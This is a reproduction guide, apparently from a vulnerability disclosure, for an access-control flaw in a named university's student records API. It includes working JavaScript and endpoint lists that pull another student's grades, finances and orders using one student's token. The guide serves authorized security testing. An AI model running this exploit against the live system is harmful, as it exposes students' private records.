# Safe Reproduction

This page describes a safe internal reproduction workflow. It must only be used by authorized university staff or approved testers.

## Preconditions

- Two approved test student accounts: Student A and Student B.
- Valid Student A token obtained through normal login.
- Read-only testing window.
- No mutation endpoint testing unless separately approved.

## Manual Flow

1. Resolve Student A's internal student ID from the normal authenticated session context.
2. Call the classdates endpoint for Student A.
3. Inspect nested `StudentSections` for any `ses_studentid` not equal to Student A.
4. Select one approved representative Student B ID.
5. Call read-only endpoints using Student A's token and Student B's ID.
6. Verify whether the backend returns `403` or incorrectly returns Student B's data.

## Source Leak Request Shape

```http
GET /api/v1.0/classes/student/classdates?ses_studentid={studentAId}&ses_start=2026-05-01&ses_stop=2026-05-31
Authorization: Bearer {studentA_token}
Accept: application/json
```

## Read-Only Verification Targets

```text
GET /api/v1.0/students/{studentBId}?select=student_degreeplans,cohortgroupmebers
GET /api/v1.0/sessions/?ses_studentid={studentBId}
GET /api/v1.0/testscores/student/{studentBId}
GET /api/v1.0/financial/statstudentreceivables?ses_studentid={studentBId}
GET /api/v1.0/orders/?ses_studentid={studentBId}
GET /api/v1.0/shoppingsessions/?ses_studentid={studentBId}
```

## Minimal Pseudocode

The following pseudocode is intentionally limited to read-only verification and should not be used for bulk extraction.

```js
const token = process.env.SIS_TOKEN;
const uid = process.env.SIS_UID;
const base = 'https://apisis.umt.edu.vn/api/v1.0/';
const headers = { Authorization: `Bearer ${token}`, Accept: 'application/json' };

async function get(path) {
  const res = await fetch(base + path, { headers });
  const json = await res.json();
  await new Promise((resolve) => setTimeout(resolve, 450));
  return { status: res.status, json };
}

const own = await get(`students/sessions/${uid}`);
const studentAId = own.json.ses_studentid;

const classes = await get(
  `classes/student/classdates?ses_studentid=${studentAId}` +
  `&ses_start=2026-05-01&ses_stop=2026-05-31`
);

let studentBId = null;
for (const cls of classes.json) {
  for (const ss of cls.StudentSections || []) {
    if (ss.ses_studentid && ss.ses_studentid !== studentAId) {
      studentBId = ss.ses_studentid;
      break;
    }
  }
  if (studentBId) break;
}

const checks = [
  `students/${studentBId}?select=student_degreeplans,cohortgroupmebers`,
  `sessions/?ses_studentid=${studentBId}`,
  `testscores/student/${studentBId}`,
  `financial/statstudentreceivables?ses_studentid=${studentBId}`,
  `orders/?ses_studentid=${studentBId}`,
  `shoppingsessions/?ses_studentid=${studentBId}`
];

for (const path of checks) {
  const result = await get(path);
  console.log(path, result.status);
}
```

## Safe Scope-Estimation Pseudocode

The correct confidential report also included a safer scope-estimation method. It records counts and hashes only, without calling detailed profile, grade, or financial endpoints for every exposed ID.

```text
PSEUDOCODE ONLY - SAFE SCOPE ESTIMATION

dateRanges = [
  { start: "2025-09-01", stop: "2025-12-31", label: "Fall 2025" },
  { start: "2026-01-01", stop: "2026-04-30", label: "Spring 2026" },
  { start: "2026-05-01", stop: "2026-05-31", label: "May 2026" }
]

allVictimHashes = empty set

for each range in dateRanges:
  response = GET /classes/student/classdates
    ?ses_studentid={studentAId}
    &ses_start={range.start}
    &ses_stop={range.stop}

  idsInRange = empty set

  for each classItem in response:
    for each sectionItem in classItem.StudentSections:
      id = sectionItem.ses_studentid
      if id exists and id != studentAId:
        idsInRange.add(id)
        allVictimHashes.add(SHA256(id).substring(0, 12))

  print range.label, classCount, studentSectionCount, idsInRange.size

print "Total unique non-current-student IDs (hashed):", allVictimHashes.size
```

## Safety Requirements

- Do not store bearer tokens in source files.
- Do not bulk dump student records.
- Do not call payment, e-form, upload, attendance, or grade mutation endpoints.
- Revoke or rotate test tokens after validation.
